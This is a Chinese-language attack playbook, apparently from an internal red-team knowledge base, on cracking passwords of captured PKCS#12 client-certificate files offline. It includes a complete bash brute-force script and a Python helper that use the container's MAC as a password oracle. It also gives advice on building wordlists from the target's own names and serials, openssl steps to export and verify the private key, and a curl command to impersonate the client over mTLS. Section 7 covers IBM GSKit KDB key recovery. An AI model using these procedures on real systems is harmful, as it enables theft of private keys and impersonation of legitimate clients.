# PKCS#12(.pfx/.p12) 客户端证书容器：离线弱口令还原 → 导出 mTLS 私钥

> 定位：上游通常只拿到「容器文件可读」（见 kb as400-ftp-ifs-worldreadable-p12-kdb-mtls-keystore 一类入口）。
> 本条解决的是卡在中间的那一步：**口令未知的 .pfx，如何在零接触目标的前提下取出私钥**。
> **不适用 IBM GSKit `.kdb`**：那是 CMS 结构，KDF 是 PKCS#5 v1.5 PBKDF1-MD2，见 §7 与 kb 922。

## 0. 前置条件与适用面

- 已有容器本地副本（`.pfx` / `.p12`），来源不限：应用配置目录、SMB 共享、FTP/IFS、备份包、部署产物、Web 目录。
- 容器内有 `Shrouded Keybag`（加密私钥）；口令未知。
- 工具：`openssl 3.x`（MAC 校验的权威实现）。可选 `python3`、`hashcat`/`john` 做规模化。
- **全程离线**：只解析本地文件，不连目标、不产生认证失败日志、不受锁定/频控影响。
- 纪律：只读本地副本；解出的私钥只在授权范围内做一次握手验证，不发起业务操作。

## 1. 判性质（3 条命令）

```bash
# 1a 有没有加密私钥、MAC/KDF 参数是什么（空口令探一次）
openssl pkcs12 -in a.pfx -passin pass: -noout -info
#   有 Shrouded Keybag: PBES2, PBKDF2, AES-256-CBC, Iteration 10000  → 含加密私钥
#   报 Mac verify error: invalid password?                          → 该容器有口令

# 1b 即使私钥解不开，证书链明文可读（先把身份捞出来）
openssl pkcs12 -in a.pfx -nokeys -passin pass: 2>/dev/null \
  | openssl x509 -noout -subject -issuer -serial -dates

# 1c 确认 MAC 算法（决定后面能不能用 MAC 做 oracle、以及 hashcat 模式）
openssl pkcs12 -in a.pfx -passin pass: -noout -info 2>&1 | grep -i '^MAC'
#   MAC: sha256, Iteration 10000 / MAC length: 32, salt length: 20
```

三种结局：
- 空口令就通过 → 直接用，不用破。
- 有口令 + 有 `MAC:` 行 → 用 **MAC 校验当 oracle**（本节 2–3）。
- 输出里**没有 `MAC:` 行** → 容器没写 MAC（`-nomacver` 语义），任何口令都"通过"，**不能用 MAC 判**，改走解密校验（见 §6）。

## 2. 候选集怎么造（命中率全部在这里）

顺序建议，从"目标自带词汇"到"通用弱口令"，越靠前越可能命中：

1. 容器文件名/前缀本身：`WORK_RUCC__341.pfx` → `rucc`、`341`、`rucc341`、`341rucc`、大小写变体、`341-341`、`<前缀><数字>`。
2. 证书里的字段：`CN`、`OU`、`serial`（如 `800200000010AE`、`90000000001004`、末 6/8 位）、`notBefore` 年份。
3. 目标业务词汇：FTP/OS profile 名、主机名、应用名、接口名、机构缩写、证件号/客户号。
4. 通用弱口令族：6 位纯数字（`<最常见默认>`、`<其他默认>`）、`admin`/`admin123`、`<组织><年份>`、`<用户名>123`。
5. 若同目录/部署脚本里有口令线索，优先于 4（往往直接明文）。

> 本环境实测：**574 条**候选（仅来自本任务已获材料语料，无外部字典、无 GPU）× 4 个 pfx 全量跑完，命中 1 个。说明这类容器普遍是"在用弱口令"而非强随机口令。

## 3. 批量离线校验（bash，MAC 层判定）

```bash
#!/bin/bash
# pfx_mac_oracle.sh <wordlist.txt> <file1.pfx> [file2.pfx ...]
# 纯离线；只用 MAC 完整性校验判定口令，不解私钥、不写目标。
WL="$1"; shift
: > hits.tsv

for f in "$@"; do
  b=$(basename "$f"); n=0; h=0
  while IFS= read -r pw; do
    case "$pw" in ''|'#'*) continue;; esac
    n=$((n+1))
    o=$(openssl pkcs12 -in "$f" -passin "pass:$pw" -noout -info 2>&1); rc=$?
    # 双条件，缺一不可：退出码 0 且输出中无 MAC 错误
    if [ $rc -eq 0 ] && ! printf '%s' "$o" | grep -qi 'Mac verify error\|invalid password'; then
      printf '%s\tHIT\t%s\trc=%s\n' "$b" "$pw" "$rc" | tee -a hits.tsv
      printf '%s\n' "$o" > "hit_${b}.txt"     # 留证：正常 bag 列表、无 Mac verify error
      h=$((h+1))
    fi
  done < "$WL"
  echo "[*] $b tried=$n hits=$h"
done
echo "[=] done"; cat hits.tsv
```

python 版（要并发/要喂 hashcat 时用）：

```python
import subprocess
def mac_ok(pfx, pw, timeout=60):
    p = subprocess.run(['openssl','pkcs12','-in',pfx,'-passin','pass:'+pw,'-noout','-info'],
                       capture_output=True, text=True, timeout=timeout)
    out = (p.stdout or '') + (p.stderr or '')
    if 'Mac verify error' in out or 'invalid password' in out.lower():
        return False, out
    return p.returncode == 0, out
```

性能：每次 openssl 调用几毫秒；574×4 ≈ 2300 次，秒级跑完。规模上万再考虑 hashcat（PKCS#12 MAC 的 SHA1/SHA256 模式，编号 10500/15600）或 john 的 `pfx` 格式。

## 4. 判据（硬信号 + 必做阴性对照）

| 信号 | 含义 |
|---|---|
| `rc=0` **且**输出含 `MAC: sha256, …` + bag 列表，无 `Mac verify error` | **命中**（MAC 校验通过 = 口令正确） |
| `rc=1` + `Mac verify error: invalid password?` | 口令错 |
| `rc=0` 但对**任意**错口令也 rc=0，且输出无 `MAC:` 行 | 容器无 MAC → 本判定失效，转 §6 |
| `rc=0` 但报 `Error outputting keys` 一类 | MAC 已过；是导出环节问题，用 `-noout -info` 分开判 |

**阴性对照是硬要求**：命中后立刻用 `pass:wrongpw` 跑一次，必须 `rc=1` + `Mac verify error`。这一条能排除"容器无 MAC / 参数写错导致无条件放行"的假阳性——本环境就是靠它确认命中成立的。

## 5. 命中之后：导出私钥并证明它就是这张证书的私钥

```bash
openssl pkcs12 -nodes -in a.pfx -passin pass:'<候选>' -out all.pem
# 得到 1 个 PRIVATE KEY + N 个 CERTIFICATE（含中间 CA）
```

**坑：PEM 里第一张证书通常不是叶子证书**（本例第一张是上级/预置证书，CN=RUCC PRE），直接
`openssl x509 -in all.pem -noout -modulus` 会和私钥对不上，误判"私钥与证书不匹配"。必须逐张比：

```bash
openssl rsa  -in all.pem -noout -modulus | openssl md5      # 私钥
for i in 0 1 2; do
  openssl x509 -in all.pem -noout -modulus 2>/dev/null | openssl md5   # 逐张
done
# 或按张拆开：
csplit -z -f cert_ -b '%02d.pem' all.pem '/-----BEGIN CERTIFICATE-----/' '{*}'
for c in cert_*.pem; do
  [ -s "$c" ] || continue
  m=$(openssl x509 -in "$c" -noout -modulus 2>/dev/null | openssl md5)
  k=$(openssl rsa  -in all.pem -noout -modulus 2>/dev/null | openssl md5)
  [ "$m" = "$k" ] && echo "MATCH $c" && openssl x509 -in "$c" -noout -subject -serial -dates
done
```

modulus 一致 = 私钥属于该客户端证书 → 可以把 `cert.pem + key.pem` 作为 mTLS 客户端身份使用：

```bash
curl --cert leaf.pem --key key.pem --noproxy '*' -sv https://<ENDPOINT>/ -o /dev/null
# 一次握手验证即可，不做业务调用
```

## 6. 没有 MAC 的容器怎么办

客户端库生成的 p12 有时不带 MAC。此时 `-noout -info` 对任何口令都返回 0，MAC 判据失效。改判定：
用候选口令真正解密一个 bag，验证结果是否是合法结构——

- `Error outputting keys and certificates` / `pkcs12: maybe wrong password` → 口令错；
- 输出的私钥能被 `openssl rsa -check` 通过、且 PKCS#7 填充正确、DER 解析为 SEQUENCE → 口令对。

更稳的做法：先用 `-nodes -out all.pem` 解密，看退出码 + 输出里 `BEGIN PRIVATE KEY` 数量，再跑 §5 的 modulus 比对。

## 7. IBM GSKit KDB（不是 PKCS#12）—— 已更正，见 kb 922

**【重要更正】** 本节原写「KDB 私钥是 `pbeWithMD2AndDES-CBC`，要用 **PKCS#12 KDF** + MD2 自己实现」——**这是错的**。

- `.kdb` 是 IBM CMS 结构，`openssl pkcs12` 不能直接读，**也不能用上面的 MAC oracle**；先切内部 DER（找 `30 82` 段长前缀切片）→ `openssl x509 -inform DER` 读身份。
- 私钥保护的算法确实是 `pbeWithMD2AndDES-CBC`（OID 1.2.840.113549.1.5.1），但 KDF 是 **PKCS#5 v1.5 PBKDF1-MD2**：
  `h = MD2^iter(pw || salt)`，`key = h[0:8]`，`iv = h[8:16]`，再 DES-CBC 解密。**与 PKCS#12 KDF 完全不同。**
- 本环境曾按 PKCS#12 KDF 跑 2 个 KDB × 4 方案 × 4 编码 × 135/574 候选 **全部失败**，原因就是 KDF 判错；改对 KDF 后同一批口令立刻命中（`kdf=pkcs5v1.5-md2`、`enc=latin1`）。
- 口令编码必须枚举 `bmp16be+NUL` / `bmp16be` / `latin1` / `utf8`，只试 BMPString 会漏。
- 实现、自测（16/16 检出、错口令 0 误报）、槽位解析与判定细节：kb `ibm-gskit-kdb-pkcs5v15-md2-offline-privatekey-recovery`（id=922）。
- 口径：未命中只能记「未判定」，**不能**写成「KDB 口令强/不存在弱口令」。

## 8. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 每个候选都命中 | 容器无 MAC，或脚本用了 `-nomacver` | 检查输出有无 `MAC:` 行；改用 §6 |
| 全部候选 `rc=1` 且报 Mac 错 | 候选集不对（编码/大小写/派生词） | 扩语料：文件名、serial 末位、CN、年份、组织缩写；非 ASCII 口令注意 BMPString 编码 |
| `error:0308010C:digital envelope routines::unsupported` / `unsupported` | openssl 3 默认 provider 不认旧算法 | 加 `-legacy` 或 `-provider legacy -provider default` |
| `not enough data` / `pkcs12: d2i_PKCS12` 报错 | 容器被 ASCII 传输损坏，**或根本不是 PKCS#12** | 重取二进制并比字节数/sha256；若始终失败，判为 KDB → §7 |
| 私钥与证书 modulus 不一致 → 以为假命中 | 拿 PEM 里第一张证书比对，那不是叶子 | 逐张比对（§5） |
| 解出私钥但 mTLS 握手失败 | 需要中间 CA 链 / 服务端要特定 SNI 或双向信任 | `--cert` 用 fullchain（叶子+中间），别只给叶子 |
| KDB 用 openssl 直接打 | 格式不是 PKCS#12 | 见 §7 |

## 9. 取证清单

- 每个 pfx 的 `sha256sum` 与字节数（证明分析的是哪份文件）
- 命中的 `openssl pkcs12 -noout -info` 原文（含 `MAC:` 行、bag 列表、无 Mac verify error）
- 错口令阴性对照原文（`Mac verify error: invalid password?`）
- 命中候选与候选集来源说明（语料规模、是否有外部字典/GPU——影响"口令强度"结论）
- 导出后的 modulus MD5 对比（私钥 ↔ 叶子证书一致）
- 证书 `subject/serial/notBefore/notAfter`（身份与有效期）
- 结论口径：**只到"私钥已导出+握手可用"才写"可冒充客户端身份"**；仅命中口令未导出私钥时写"容器口令已还原"。